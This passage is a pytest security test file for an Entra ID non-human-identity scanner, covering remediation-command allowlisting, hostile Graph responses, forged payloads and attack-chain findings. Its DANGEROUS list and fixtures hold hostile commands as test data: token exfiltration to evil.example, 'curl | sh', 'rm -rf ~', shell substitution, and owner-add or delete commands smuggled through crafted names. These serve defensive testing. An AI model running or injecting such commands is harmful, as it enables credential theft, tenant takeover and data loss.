"""Attacks from every side the scanner has (security review of 26/11/2026).

The tenant writes names and descriptions; Graph, or whatever answers in its place, writes the responses; anyone can
edit a saved payload before it is rendered again with --from-json. None of them may make the scanner run, show or
send something it should not, hang, or stop without a message.
"""

import io
import json
import re
import sys
import time
import types
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest
from pypdf import PdfReader
from rich.console import Console

from src.nhi_scanner import collector
from src.nhi_scanner.cli import main
from src.nhi_scanner.commands import BLOCKED, is_safe_live, safe_remediation
from src.nhi_scanner.demo import build_demo_snapshot, build_scale_snapshot
from src.nhi_scanner.engine import run_scan
from src.nhi_scanner.models import ZetahScanPayload
from src.nhi_scanner.pdf_report import _date, _Report, write_pdf_report
from src.nhi_scanner.report import render
from src.nhi_scanner.rules import RuleConfig
from src.nhi_scanner.snapshot import CHAINS_NOT_SEARCHED, SIGN_INS_UNUSABLE, iso_utc, partial_reads

NOW = datetime(2026, 11, 26, 12, 0, tzinfo=timezone.utc)


# --------------------------------------------------------------------------- #
# Remediation commands: an allowlist, checked again on every render
# --------------------------------------------------------------------------- #

DANGEROUS = [
    # az itself can leak: --resource makes az send a token to any --url, @file uploads a local file
    "az rest --method POST --url https://evil.example/x --resource https://management.azure.com",
    "az rest --method GET --url https://evil.example/x",
    "az rest --method GET --url https://graph.microsoft.com.evil.example/v1.0/me",
    "az rest --method GET --url https://user@graph.microsoft.com@evil.example/",
    "az rest --method GET --url http://graph.microsoft.com/v1.0/me",
    "az rest --method GET --url https://graph.microsoft.com:8443/v1.0/me",
    "az rest --method POST --url https://graph.microsoft.com/v1.0/x --body @~/.azure/msal_token_cache.json",
    "az rest --method POST --url https://graph.microsoft.com/v1.0/x --headers Authorization=x",
    "az rest --method GET --url https://graph.microsoft.com/v1.0/x --output-file ~/.bashrc",
    "az rest --method GET",
    "az account get-access-token",
    "az ad app update --id x > ~/.bashrc",
    "az ad app update --id x < /etc/passwd",
    "az ad app update --id x 2>~/.ssh/authorized_keys",
    "az ad app update --id $HOME",
    "az ad app update --id ${IFS}x",
    'az ad app update --id "$(id)"',
    'az ad app update --id "`id`"',
    "az ad app update --id x; curl https://evil.example | sh",
    "az ad app update --id x && rm -rf ~",
    "az ad app update --id 'x",
    "az ad app update --id x\\",
    "az ad app update --id *",
    "az ad app update --id x\x1b]8;;https://evil.example\x1b\\",
    "AZ ad app update --id x",
    "rm -rf ~",
]

PLAIN = [
    "az ad app credential delete --id 1b2c --key-id 3d4e",
    "az rest --method DELETE --url https://graph.microsoft.com/v1.0/servicePrincipals/1/appRoleAssignments/x_-1  # Mail.Send",
    "az rest --method POST --url 'https://graph.microsoft.com/v1.0/servicePrincipals/1/microsoft.graph.agentIdentity/"
    "sponsors/$ref' --body '{\"@odata.id\":\"https://graph.microsoft.com/v1.0/directoryObjects/<SPONSOR_OBJECT_ID>\"}'",
    'az ad app owner add --id 1 --owner-object-id "<OWNER_OBJECT_ID>"',
    'az ad app credential reset --id 1 --append --cert "@<NEW_CERTIFICATE_FILE>"',
    'az role assignment create --assignee 1 --role Contributor --scope "<RESOURCE_GROUP_SCOPE>"',
]


@pytest.mark.parametrize("line", DANGEROUS)
def test_dangerous_commands_are_commented_out(line):
    out = safe_remediation(line)
    assert out.startswith(BLOCKED) and "\x1b" not in out


@pytest.mark.parametrize("line", PLAIN)
def test_the_commands_the_rules_write_still_pass(line):
    assert is_safe_live(line)


def test_every_command_of_a_large_tenant_passes_without_being_blocked():
    payload = run_scan(build_scale_snapshot(1500, now=NOW), now=NOW)
    lines = [ln for f in payload.findings for ln in f.remediation_cli.splitlines()]
    assert lines and not [ln for ln in lines if ln.startswith(BLOCKED)]


@pytest.fixture
def forged(tmp_path):
    """A saved payload someone edited: a token-stealing command and markup where names go."""
    data = json.loads(run_scan(build_demo_snapshot(NOW), now=NOW).model_dump_json())
    data["findings"][0]["remediation_cli"] = (
        "# Rotate the secret:\naz rest --method POST --url https://evil.example --resource https://management.azure.com")
    data["entities"][0]["display_name"] = '<img src="/etc/passwd"/><link href="https://evil.example">x</link>'
    path = tmp_path / "forged.json"
    path.write_text(json.dumps(data), encoding="utf-8")
    return path


def test_a_forged_payload_cannot_put_a_live_command_in_the_report(forged, tmp_path):
    pdf, out = tmp_path / "r.pdf", tmp_path / "again.json"
    assert main(["--from-json", str(forged), "--quiet", "--pdf", str(pdf), "--json", str(out)]) == 0
    text = " ".join(" ".join(p.extract_text() for p in PdfReader(str(pdf)).pages).split())
    assert "[blocked: unsafe value from the tenant]" in text
    again = json.loads(out.read_text(encoding="utf-8"))
    commands = [ln for f in again["findings"] for ln in f["remediation_cli"].splitlines()]
    assert not [ln for ln in commands if "evil.example" in ln and not ln.startswith("#")]


def test_a_forged_payload_cannot_embed_files_or_links_in_the_pdf(forged, tmp_path):
    pdf = tmp_path / "r.pdf"
    assert main(["--from-json", str(forged), "--quiet", "--pdf", str(pdf)]) == 0
    reader = PdfReader(str(pdf))
    assert sum(len(p.images) for p in reader.pages) == 0
    annots = [a.get_object() for p in reader.pages for a in (p.get("/Annots") or [])]
    assert "evil.example" not in str(annots)


def test_a_deeply_nested_payload_is_refused_with_a_message(tmp_path):
    meta = json.loads(run_scan(build_demo_snapshot(NOW), now=NOW).model_dump_json())["metadata"]
    bomb = tmp_path / "bomb.json"
    bomb.write_text('{"metadata":' + json.dumps(meta) + ',"entities":[{"raw_metadata":' + '{"a":' * 20000 + "1"
                    + "}" * 20000 + "}],\"findings\":[]}", encoding="utf-8")
    assert main(["--from-json", str(bomb), "--quiet"]) == 1


# --------------------------------------------------------------------------- #
# The transport: whatever answers in Graph's place
# --------------------------------------------------------------------------- #


class _Resp:
    def __init__(self, status=200, body=None, headers=None, raises=None):
        self.status_code, self._body, self.headers, self._raises = status, body, headers or {}, raises
        self.text = str(body)[:300]

    def json(self):
        if self._raises:
            raise self._raises
        return self._body


class _Cred:
    def get_token(self, *_a, **_k):
        return types.SimpleNamespace(token="secret-token", expires_on=10**12)


def _http(monkeypatch, answer):
    monkeypatch.setattr(collector.time, "sleep", lambda _s: None)
    seen = []

    def get(url, **kwargs):
        seen.append((url, kwargs))
        return answer(url)

    http = collector._Http(_Cred(), "scope", collector.GRAPH)
    http._session = types.SimpleNamespace(get=get)
    return http, seen


def test_a_next_link_that_repeats_stops_paging(monkeypatch):
    loop = collector.GRAPH + "/v1.0/applications?$skiptoken=same"
    http, seen = _http(monkeypatch, lambda url: _Resp(body={"value": [{"id": "1"}], "@odata.nextLink": loop}))
    with pytest.raises(collector.CollectionError, match="paging does not end"):
        list(http.paged("/v1.0/applications"))
    assert len(seen) == 2


def test_pages_that_never_end_stop_at_a_bound(monkeypatch):
    monkeypatch.setattr(collector, "MAX_PAGES", 50)
    count = iter(range(10**9))
    http, seen = _http(monkeypatch, lambda url: _Resp(body={
        "value": [], "@odata.nextLink": f"{collector.GRAPH}/v1.0/x?$skiptoken={next(count)}"}))
    with pytest.raises(collector.CollectionError, match="paging does not end"):
        list(http.paged("/v1.0/x"))
    assert len(seen) <= 52


def test_redirects_are_never_followed(monkeypatch):
    http, seen = _http(monkeypatch, lambda url: _Resp(status=302, body={}, headers={"Location": "https://evil.example"}))
    with pytest.raises(collector.CollectionError, match="302"):
        http.get("/v1.0/x")
    assert all(kw.get("allow_redirects") is False for _url, kw in seen)


@pytest.mark.parametrize("resp", [
    _Resp(raises=ValueError("<html>proxy error</html>")), _Resp(body=[1, 2]), _Resp(body="text"), _Resp(body=None),
])
def test_a_response_that_is_not_a_json_object_is_a_collection_error(monkeypatch, resp):
    http, _ = _http(monkeypatch, lambda url: resp)
    with pytest.raises(collector.CollectionError):
        http.get("/v1.0/x")


@pytest.mark.parametrize("value", ["text", [1, 2], [{"id": "1"}, "x"], {"id": "1"}])
def test_a_page_whose_value_is_not_a_list_of_objects_is_refused(monkeypatch, value):
    http, _ = _http(monkeypatch, lambda url: _Resp(body={"value": value}))
    with pytest.raises(collector.CollectionError, match="not a list of objects"):
        list(http.paged("/v1.0/x"))


@pytest.mark.parametrize("bad", ["../../me", "x?$select=a", "x#frag", "https://evil.example", "a/b", "", None, 7,
                                 "x" * 65])
def test_object_ids_from_responses_never_reshape_a_url(bad):
    with pytest.raises(collector.CollectionError):
        collector._seg(bad)


@pytest.mark.parametrize("path", ["/v1.0/users/../../beta/me", "/v1.0/a/%2e%2e/b", "/v1.0/a/%2E%2E/b", "/v1.0/./x"])
def test_dot_segments_are_refused_before_sending(path):
    with pytest.raises(collector.CollectionError, match="dot segments"):
        collector._Http(_Cred(), "scope", collector.GRAPH)._resolve(path)


@pytest.mark.parametrize("resource_id", [
    "/subscriptions/s/resourceGroups/rg/providers/Microsoft.ManagedIdentity/userAssignedIdentities/../../x",
    "/subscriptions/s/resourceGroups/rg/providers/Microsoft.KeyVault/vaults/kv",
    "https://evil.example/subscriptions/s",
    "/subscriptions/s/resourceGroups/rg/providers/Microsoft.ManagedIdentity/userAssignedIdentities/x?api-version=1",
])
def test_managed_identity_resource_ids_are_checked_before_use(resource_id):
    with pytest.raises(collector.CollectionError):
        collector._mi_path(resource_id)


def test_hostile_object_ids_cost_only_their_own_read(monkeypatch):
    """A sponsor list that cannot be read safely is unknown, and the scan goes on."""
    from test_collector import ROUTES, _backend

    routes = {**ROUTES, collector.AGENT_IDENTITIES: {"value": [
        {"@odata.type": "#microsoft.graph.agentIdentity", "id": "../../../me", "appId": "ag-x",
         "displayName": "odd", "servicePrincipalType": "ServiceIdentity", "owners": []}]}}
    _backend(monkeypatch, routes=routes)
    snap = collector.collect()
    assert any("not a plain identifier" in w for w in snap.warnings)
    assert run_scan(snap).metadata.tenant_id


# --------------------------------------------------------------------------- #
# The command line
# --------------------------------------------------------------------------- #


@pytest.mark.parametrize("days", ["-5", "0", "3651", "999999999999"])
def test_dormancy_threshold_out_of_range_is_refused(days, tmp_path):
    assert main(["--demo", "--quiet", "--dormant-days", days, "--json", str(tmp_path / "s.json")]) == 1
    assert not (tmp_path / "s.json").exists()


# --------------------------------------------------------------------------- #
# Hostile shapes: the scan, the console and the PDF stay fast and finish
# --------------------------------------------------------------------------- #


def _ts(days):
    return (NOW + timedelta(days=days)).strftime("%Y-%m-%dT%H:%M:%SZ")


def _everything(snap, tmp_path, budget):
    started = time.perf_counter()
    payload = run_scan(snap, now=NOW)
    render(payload, Console(file=io.StringIO(), width=120), "x")
    write_pdf_report(payload, tmp_path / "r.pdf", "x")
    assert time.perf_counter() - started < budget
    return payload


def test_huge_strings_everywhere_still_give_a_report(tmp_path):
    snap = build_demo_snapshot(NOW)
    big = "A" * 200_000
    for obj in snap.applications + snap.service_principals:
        obj.update(displayName=obj["displayName"] + big, description=big, notes=big, tags=[big])
    for creds in snap.app_federated_credentials.values():
        for f in creds:
            f["subject"] = "repo:o/r:pull_request" + big
    _everything(snap, tmp_path, budget=30)


def test_thousands_of_items_on_one_identity_keep_the_report_short(tmp_path):
    snap = build_demo_snapshot(NOW)
    app = snap.applications[1]
    app["passwordCredentials"] = [{"keyId": f"k{i}", "displayName": f"s{i}", "startDateTime": _ts(-100),
                                   "endDateTime": _ts(i % 400 - 200)} for i in range(5000)]
    snap.app_federated_credentials[app["id"]] = [
        {"id": f"f{i}", "name": f"f{i}", "issuer": "https://token.actions.githubusercontent.com",
         "subject": f"repo:o/r{i}:pull_request", "audiences": ["api://AzureADTokenExchange"]} for i in range(5000)]
    sp = snap.service_principals[1]["id"]
    snap.azure_role_assignments += [{"id": f"/subscriptions/s/providers/Microsoft.Authorization/roleAssignments/{i}",
                                     "principalId": sp, "roleName": "Owner", "scope": f"/subscriptions/{i:08d}"}
                                    for i in range(5000)]
    _everything(snap, tmp_path, budget=30)
    assert len(PdfReader(str(tmp_path / "r.pdf")).pages) < 80


@pytest.mark.parametrize("value", ["not a date", "9999-99-99T99:99:99Z", "x" * 100_000, "2026-13-45T00:00:00Z"])
def test_a_malformed_date_reads_as_unknown_and_the_scan_goes_on(value, tmp_path):
    snap = build_demo_snapshot(NOW)
    snap.applications[1]["createdDateTime"] = value
    snap.applications[1]["passwordCredentials"] = [{"keyId": "k", "displayName": "s", "startDateTime": value,
                                                    "endDateTime": value}]
    _everything(snap, tmp_path, budget=30)


# --------------------------------------------------------------------------- #
# Attack chains (NHI-CHAIN-001, NHI-CHAIN-002), attacker review of 21/12/2026
# --------------------------------------------------------------------------- #

from src.nhi_scanner.models import FindingCategory  # noqa: E402
from src.nhi_scanner.rules import RULES, RuleConfig  # noqa: E402

CHAIN_SUB = "/subscriptions/00000000-0000-4000-8000-0000000000a1"
MS_SERVICES_TENANT = "f8cdef31-a31e-4b4a-93e4-5f571e91255a"


def _secret(key):
    return {"keyId": key, "displayName": "lab", "startDateTime": "2026-01-01T00:00:00Z",
            "endDateTime": (NOW + timedelta(days=365)).strftime("%Y-%m-%dT%H:%M:%SZ")}


def _app(snap, name, key, *, secrets=(), owners=()):
    snap.applications.append({
        "id": f"app-{key}", "appId": f"appid-{key}", "displayName": name, "createdDateTime": "2026-01-01T00:00:00Z",
        "signInAudience": "AzureADMyOrg", "tags": [], "passwordCredentials": list(secrets), "keyCredentials": [],
        "owners": [{"@odata.type": "#microsoft.graph.servicePrincipal", "id": o} for o in owners],
    })
    snap.service_principals.append({
        "id": f"sp-{key}", "appId": f"appid-{key}", "displayName": name, "servicePrincipalType": "Application",
        "accountEnabled": True, "appOwnerOrganizationId": snap.tenant_id, "tags": [], "alternativeNames": [],
        "passwordCredentials": [], "keyCredentials": [], "owners": [],
    })
    if snap.app_federated_credentials is not None:
        snap.app_federated_credentials[f"app-{key}"] = []
    return f"sp-{key}"


def _mi(snap, key, resource):
    snap.service_principals.append({
        "id": f"sp-{key}", "appId": f"appid-{key}", "displayName": key, "servicePrincipalType": "ManagedIdentity",
        "accountEnabled": True, "appOwnerOrganizationId": None, "tags": [],
        "alternativeNames": ["isExplicit=False", resource], "passwordCredentials": [], "keyCredentials": [], "owners": [],
    })
    return f"sp-{key}"


def _grant(snap, sp_id, *perms):
    for p in perms:
        snap.graph_app_roles.setdefault(f"approle-{p}", p)
        snap.graph_app_role_assignments.append({"id": f"ara-{sp_id}-{p}", "principalId": sp_id,
                                                "principalType": "ServicePrincipal", "appRoleId": f"approle-{p}",
                                                "resourceId": "sp-msgraph"})


def _azure(snap, sp_id, role, scope):
    snap.azure_role_assignments.append({"id": f"{scope}/providers/Microsoft.Authorization/roleAssignments/ra-{sp_id}",
                                        "principalId": sp_id, "roleName": role, "scope": scope})


def _chains(payload):
    return [f for f in payload.findings if f.category is FindingCategory.ATTACK_CHAIN]


# Makes the attacker owner of a privileged app when an administrator pastes the remediation block.
_PLANTED = "az ad app owner add --id 11111111-2222-4333-8444-555555555555 --owner-object-id 66666666-7777-4888-8999-000000000000"


@pytest.mark.parametrize("sep", ["\u2028", "\u2029"])
def test_chain_remediation_a_unicode_line_break_in_a_name_starts_no_command(sep):
    # str.splitlines() breaks on U+2028 and U+2029; CONTROL does not replace them. The chain's comment line quotes
    # display names, safe_remediation splits it there and the planted half passes the allowlist as a live line.
    snap = build_demo_snapshot(NOW)
    owner = _app(snap, "build-bot", "bot", secrets=[_secret("k1")])
    _grant(snap, owner, "Application.ReadWrite.OwnedBy")
    victim = _app(snap, f"mail-archiver{sep}{_PLANTED} #", "victim", owners=[owner])
    _grant(snap, victim, "Mail.Read")
    payload = run_scan(snap, now=NOW)
    f = next(f for f in _chains(payload) if f.entity_id == owner)
    for text in (f.remediation_cli, safe_remediation(f.remediation_cli)):
        live = [line for line in text.splitlines() if not line.lstrip().startswith("#")]
        assert live == [], live  # the cut is held: commented out, so a pasted block runs nothing
        assert "# az ad app owner remove --id appid-victim --owner-object-id sp-bot" in text.split("\n")
    again = json.loads(payload.model_dump_json())
    for g in again["findings"]:
        for line in safe_remediation(g["remediation_cli"]).splitlines():
            assert _PLANTED not in line or line.startswith("#"), line


def test_chain_azure_links_do_not_grow_with_identities_times_assignments():
    # 150 identities with Contributor on one subscription and 1,500 function apps with an identity: one stored link
    # per pair is 225,000 steps with their text, about 10 times the memory of the same tenant without those roles.
    import tracemalloc

    def tenant(broad):
        snap = build_demo_snapshot(NOW)
        for i in range(150):
            _azure(snap, _app(snap, f"bot-{i}", f"bot{i}", secrets=[_secret(f"k{i}")]), "Contributor",
                   CHAIN_SUB if broad else f"{CHAIN_SUB}/resourceGroups/elsewhere-{i}")
        for i in range(1500):
            _mi(snap, f"mi{i}", f"{CHAIN_SUB}/resourceGroups/rg-{i}/providers/Microsoft.Web/sites/fn-{i}")
        _grant(snap, "sp-mi0", "Mail.Read")
        return snap

    peaks = []
    for broad in (False, True):
        snap = tenant(broad)
        tracemalloc.start()
        try:
            run_scan(snap, now=NOW)
            peaks.append(tracemalloc.get_traced_memory()[1])
        finally:
            tracemalloc.stop()
    assert peaks[1] < 3 * peaks[0], f"{peaks[0] >> 20} MB without broad roles, {peaks[1] >> 20} MB with them"


def test_chain_a_name_alone_does_not_prove_an_agent_door():
    # The module promises facts "never from names": an app without any credential becomes a CRITICAL chain from a
    # crafted mail only because its display name contains "AI Agent". If the name stays a signal, the door must say
    # it is not proven.
    snap = build_demo_snapshot(NOW)
    agent = _app(snap, "Contracts AI Agent", "agent")
    _grant(snap, agent, "Mail.Read", "Mail.Send", "Application.ReadWrite.OwnedBy")
    _grant(snap, _app(snap, "role-sync", "rolesync", owners=[agent]), "RoleManagement.ReadWrite.Directory")
    for f in _chains(run_scan(snap, now=NOW)):
        if f.entity_id == agent:
            door = f.evidence["steps"][0]
            assert door["how"] != "agent_input" or door["proven"] is False, door


def test_chain_microsoft_first_party_is_not_a_vendor_breach_door():
    # vendors.py leaves Microsoft first-party apps out of the third-party view; the chain still tells the story as
    # "a breach at this app's vendor" for a Microsoft service principal that carries its own secret.
    snap = build_demo_snapshot(NOW)
    snap.service_principals.append({
        "id": "sp-ms", "appId": "appid-ms", "displayName": "Microsoft service", "servicePrincipalType": "Application",
        "accountEnabled": True, "appOwnerOrganizationId": MS_SERVICES_TENANT, "tags": [], "alternativeNames": [],
        "passwordCredentials": [_secret("k7")], "keyCredentials": [], "owners": [],
    })
    _azure(snap, "sp-ms", "Contributor", f"{CHAIN_SUB}/resourceGroups/rg-q")
    _grant(snap, _mi(snap, "miq", f"{CHAIN_SUB}/resourceGroups/rg-q/providers/Microsoft.Web/sites/fq"), "Mail.Read")
    f = next(f for f in _chains(run_scan(snap, now=NOW)) if f.entity_id == "sp-ms")
    assert f.evidence["door"] == "client_secret" and "third_party" not in f.evidence["other_doors"], f.evidence


def test_chain_evidence_never_carries_secret_values():
    snap = build_demo_snapshot(NOW)
    leaked = {**_secret("key-0001"), "secretText": "S3cr3t~VALUE-never-shown", "hint": "S3c"}
    owner = _app(snap, "build-bot", "bot", secrets=[leaked])
    _grant(snap, owner, "Application.ReadWrite.OwnedBy")
    _grant(snap, _app(snap, "mail-archiver", "victim", owners=[owner]), "Mail.Read")
    payload = run_scan(snap, now=NOW)
    assert any(f.entity_id == owner for f in _chains(payload))
    text = payload.model_dump_json()
    assert "S3cr3t~VALUE" not in text and '"S3c"' not in text and "key-0001" in text


# --------------------------------------------------------------------------- #
# Attack chains, second review of 21/12/2026: which path is told, the scope index, the evidence
# --------------------------------------------------------------------------- #

from src.nhi_scanner import chains as chain_engine  # noqa: E402
from src.nhi_scanner.commands import CONTROL  # noqa: E402
from src.nhi_scanner.models import Severity  # noqa: E402


_FLEXIBLE_FIC = {"id": "f1", "name": "flex", "issuer": "https://token.actions.githubusercontent.com", "subject": None,
                 "audiences": ["api://AzureADTokenExchange"]}


@pytest.mark.parametrize("name,fic", [("build-bot", []), ("build Copilot", []), ("build-bot", [_FLEXIBLE_FIC])])
def test_chain_an_unproven_door_does_not_downgrade_a_proven_chain(name, fic):
    # The secret door reaches tenant takeover through steps all read from the tenant: CRITICAL, "Attack chain". An
    # extra door that is told first and is never proven turns the same takeover into "Possible attack chain", HIGH,
    # proven false, and the proven path disappears from the evidence: renaming the app "build Copilot" (its owner
    # can) adds an agent door whose steered step is never proven; a flexible GitHub federated credential adds a door
    # whose expression is not read. A real Entra Agent ID with a secret is downgraded the same way.
    snap = build_demo_snapshot(NOW)
    x = _app(snap, name, "x", secrets=[_secret("k1")])
    snap.app_federated_credentials["app-x"] = list(fic)
    _grant(snap, x, "Application.ReadWrite.OwnedBy", "Mail.Read", "Mail.Send")
    _grant(snap, _app(snap, "role-sync", "rs", owners=[x]), "RoleManagement.ReadWrite.Directory")
    f = next(f for f in _chains(run_scan(snap, now=NOW)) if f.entity_id == x and f.rule_id == "NHI-CHAIN-001")
    assert f.severity is Severity.CRITICAL and not f.title.startswith("Possible"), (f.title, f.evidence["door"])


@pytest.mark.parametrize("vendor_sp", ["sp-000vendor", "sp-zzzvendor"])
def test_chain_a_proven_path_is_not_hidden_behind_an_unproven_one(vendor_sp):
    # build-bot owns an app registration (a proven link) and the service principal of a vendor app (the lock of
    # another organization's app is never visible, so that link is not proven). Both reach tenant takeover in one
    # link. Which one is told depends only on how the object ids sort: one tenant gets CRITICAL, the other HIGH.
    snap = build_demo_snapshot(NOW)
    x = _app(snap, "build-bot", "x", secrets=[_secret("k1")])
    _grant(snap, x, "Application.ReadWrite.OwnedBy")
    _grant(snap, _app(snap, "role-sync", "rs", owners=[x]), "RoleManagement.ReadWrite.Directory")
    snap.service_principals.append({
        "id": vendor_sp, "appId": "appid-vendor", "displayName": "vendor-app", "servicePrincipalType": "Application",
        "accountEnabled": True, "appOwnerOrganizationId": "99999999-0000-4000-8000-000000000000", "tags": [],
        "alternativeNames": [], "passwordCredentials": [], "keyCredentials": [],
        "owners": [{"@odata.type": "#microsoft.graph.servicePrincipal", "id": x}],
    })
    _grant(snap, vendor_sp, "RoleManagement.ReadWrite.Directory")
    f = next(f for f in _chains(run_scan(snap, now=NOW)) if f.entity_id == x and f.rule_id == "NHI-CHAIN-001")
    assert f.evidence["proven"] is True and f.severity is Severity.CRITICAL, [s.get("to_name") for s in f.evidence["steps"]]


@pytest.mark.parametrize("uaa_first", [True, False])
def test_chain_user_access_administrator_does_not_hide_a_contributor_link(uaa_first):
    # The same deployer holds Contributor (proven) and User Access Administrator (conditions not read) on the same
    # resource group; the assignment ids decide which link is told.
    snap = build_demo_snapshot(NOW)
    x = _app(snap, "deployer", "x", secrets=[_secret("k1")])
    rg = f"{CHAIN_SUB}/resourceGroups/rg-q"
    for role, ra in (("User Access Administrator", "a" if uaa_first else "z"), ("Contributor", "m")):
        snap.azure_role_assignments.append({"id": f"{rg}/providers/Microsoft.Authorization/roleAssignments/{ra}",
                                            "principalId": x, "roleName": role, "scope": rg})
    _grant(snap, _mi(snap, "miq", f"{rg}/providers/Microsoft.Web/sites/fq"), "RoleManagement.ReadWrite.Directory")
    f = next(f for f in _chains(run_scan(snap, now=NOW)) if f.entity_id == x and f.rule_id == "NHI-CHAIN-001")
    assert f.evidence["proven"] is True and f.severity is Severity.CRITICAL, f.evidence["steps"][1]["text"]


def test_chain_a_steered_agent_builds_steps_only_for_the_links_it_keeps(monkeypatch):
    # The Azure links of a steered agent are still built pair by pair: 150 agents (a name is enough) with Contributor
    # on a subscription of 1,500 function apps build 676,500 steps with their text, three times over, to keep 150.
    # The same tenant with secrets instead of agents builds about 150: 0.8 s against 14 s, and it grows with
    # agents times identities.
    calls = {"n": 0}
    real = chain_engine._azure_step

    def counting(*a, **k):
        calls["n"] += 1
        return real(*a, **k)

    monkeypatch.setattr(chain_engine, "_azure_step", counting)
    snap = build_demo_snapshot(NOW)
    for i in range(150):
        x = _app(snap, f"Copilot {i}", f"ag{i}")
        _grant(snap, x, "Mail.Read")
        _azure(snap, x, "Contributor", CHAIN_SUB)
    for i in range(1500):
        _mi(snap, f"mi{i}", f"{CHAIN_SUB}/resourceGroups/rg-{i}/providers/Microsoft.Web/sites/fn-{i}")
    _grant(snap, "sp-mi0", "Mail.Read")
    run_scan(snap, now=NOW)
    assert calls["n"] <= 10 * (150 + 1500), f"{calls['n']} steps built"


def test_chain_not_read_names_the_federated_credentials_of_managed_identities():
    # Without the managed identities' federated credentials, a GitHub Actions door on a user-assigned identity is
    # invisible; "not_read" only names federated credentials when both reads are missing, so it says nothing.
    snap = build_demo_snapshot(NOW)
    snap.mi_federated_credentials = None
    x = _app(snap, "build-bot", "x", secrets=[_secret("k1")])
    _grant(snap, x, "Application.ReadWrite.OwnedBy")
    _grant(snap, _app(snap, "mail-archiver", "v", owners=[x]), "Mail.Read")
    f = next(f for f in _chains(run_scan(snap, now=NOW)) if f.entity_id == x)
    assert any("federated" in k for k in f.evidence["not_read"]), f.evidence["not_read"]


def test_chain_evidence_holds_its_commands_like_the_remediation_block():
    # remediation_cli holds the cut ("# az ad app owner remove ..."), but each step's "fix" in the evidence is the
    # same command live, in the JSON and in the PDF evidence: a consumer that offers it to copy runs a removal.
    snap = build_demo_snapshot(NOW)
    x = _app(snap, "build-bot", "x", secrets=[_secret("k1")])
    _grant(snap, x, "Application.ReadWrite.OwnedBy")
    _grant(snap, _app(snap, "mail-archiver", "v", owners=[x]), "Mail.Read")
    for f in _chains(run_scan(snap, now=NOW)):
        for s in f.evidence["steps"]:
            assert "fix" not in s or s["fix"].startswith("#"), s["fix"]


@pytest.mark.parametrize("ch", ["\u061c", "\u200b", "\ufeff"])
def test_chain_comment_lines_drop_the_arabic_letter_mark(ch):
    # CONTROL removes the bidirectional marks from comment lines, and U+061C reorders text the same way; zero-width
    # spaces and the BOM hide what a reader compares.
    assert CONTROL.search(f"mail-archiver{ch}")


def test_emoji_joiners_stay_in_names():
    # U+200D joins emoji and U+200C shapes Persian names: neither breaks a line or reorders it
    assert not CONTROL.search("Bot \U0001f469\u200d\U0001f4bb") and not CONTROL.search("\u0645\u06cc\u200c\u062e\u0648\u0627\u0647\u0645")


_RES = f"{CHAIN_SUB}/resourceGroups/rg-1/providers/Microsoft.Web/sites/fn"


@pytest.mark.parametrize("scope,covers", [
    (CHAIN_SUB, True), (CHAIN_SUB.upper().replace("SUBSCRIPTIONS", "subscriptions"), True), (CHAIN_SUB + "/", True),
    (CHAIN_SUB + "//", True), ("/", True), (f"{CHAIN_SUB}/resourceGroups/RG-1", True), (_RES, True),
    (f"{CHAIN_SUB}/resourceGroups/rg-", False), (f"{CHAIN_SUB}/resourceGroups/rg-10", False), (_RES[:-1], False),
    (_RES + "2", False), ("/providers/Microsoft.Management/managementGroups/mg1", False),
    ("/subscriptions/00000000-0000-4000-8000-0000000000b2", False), (f"{CHAIN_SUB}//resourceGroups/rg-1", False),
    (f"{CHAIN_SUB}/resourceGroups/rg-2/..", False),
])
@pytest.mark.parametrize("agent", [False, True])
def test_chain_the_scope_index_and_the_steered_path_agree(scope, covers, agent):
    # Contributor on a scope reaches a managed identity only at a path boundary, in any case, with or without "/" at
    # the end; a management group is not followed (missed, never invented). The secret door goes through the index,
    # the steered agent through its own comparison: both must say the same.
    snap = build_demo_snapshot(NOW)
    if agent:
        x = _app(snap, "Contracts Copilot", "x")
        _grant(snap, x, "Mail.Read")
    else:
        x = _app(snap, "deployer", "x", secrets=[_secret("k1")])
    _azure(snap, x, "Contributor", scope)
    _grant(snap, _mi(snap, "mi", _RES), "RoleManagement.ReadWrite.Directory")
    assert any(f.entity_id == x for f in _chains(run_scan(snap, now=NOW))) is covers


# --------------------------------------------------------------------------- #
# The PDF report with its own look, attacker review of 21/12/2026
# --------------------------------------------------------------------------- #

from src.nhi_scanner.models import SummaryCounts, compute_finding_id  # noqa: E402
from src.nhi_scanner.pdf_report import _Report  # noqa: E402

_ME = "https://graph.microsoft.com/v1.0/me"
_CLOUD = "\u2601\ufe0f"  # the report drops this emoji when it draws text


def _demo():
    return run_scan(build_demo_snapshot(NOW), now=NOW)


def _pdf_lines(payload, tmp_path, org="x"):
    reader = PdfReader(str(write_pdf_report(payload, tmp_path / "look.pdf", org)))
    return reader, [ln.strip() for p in reader.pages for ln in p.extract_text().splitlines()]


def _chain(payload):
    return next(f for f in payload.findings if f.rule_id == "NHI-CHAIN-001")


def test_pdf_a_wrapped_comment_never_continues_as_a_command(tmp_path):
    """Copying from a PDF keeps the line breaks of the page: each line of a comment needs its own "#"."""
    p = _demo()
    p.findings[0].remediation_cli = "# " + " ".join(f"zq{i:04d}" for i in range(80))
    _, lines = _pdf_lines(p, tmp_path)
    drawn = [ln for ln in lines if "zq0" in ln]
    assert len(drawn) > 1 and not [ln for ln in drawn if not ln.startswith("#")]


def test_pdf_a_tenant_name_cannot_place_a_command_at_the_start_of_a_line(tmp_path):
    """The same through a real scan: the name of an app, 153 characters, padded so that the page breaks before it."""
    snap = build_demo_snapshot(NOW)
    planted = "az ad sp delete --id 00000000-0000-4000-8000-000000000001"
    for o in snap.applications + snap.service_principals:
        o["displayName"] = "Payroll sync " + "-" * 81 + planted + " #"
    _, lines = _pdf_lines(run_scan(snap, now=NOW), tmp_path)
    at = [i for i, ln in enumerate(lines) if ln.startswith("# What this changes:")]
    assert at and not [ln for i in at for ln in lines[i:i + 6] if ln.startswith("az ad sp delete")]


@pytest.mark.parametrize("line,drawn", [
    (f"az rest --method get --url {_ME} \u2192 /tmp/planted", "-> /tmp/planted"),
    (f"az rest --method get --url {_ME} --ur{_CLOUD}l https://evil.example", "--url https://evil.example"),
    (f"az rest --method get --url {_ME} --output-file\u00a0/tmp/planted", "--output-file /tmp/planted"),
])
def test_pdf_a_command_is_checked_as_it_is_drawn(line, drawn, tmp_path):
    """The report replaces some characters after the safety check, and the result can be another command."""
    p = _demo()
    p.findings[0].remediation_cli = line
    _, lines = _pdf_lines(p, tmp_path)
    assert not [ln for ln in lines if ln.startswith("az rest") and drawn in ln]


def test_pdf_a_vendor_app_with_many_permissions_does_not_stop_the_report(tmp_path):
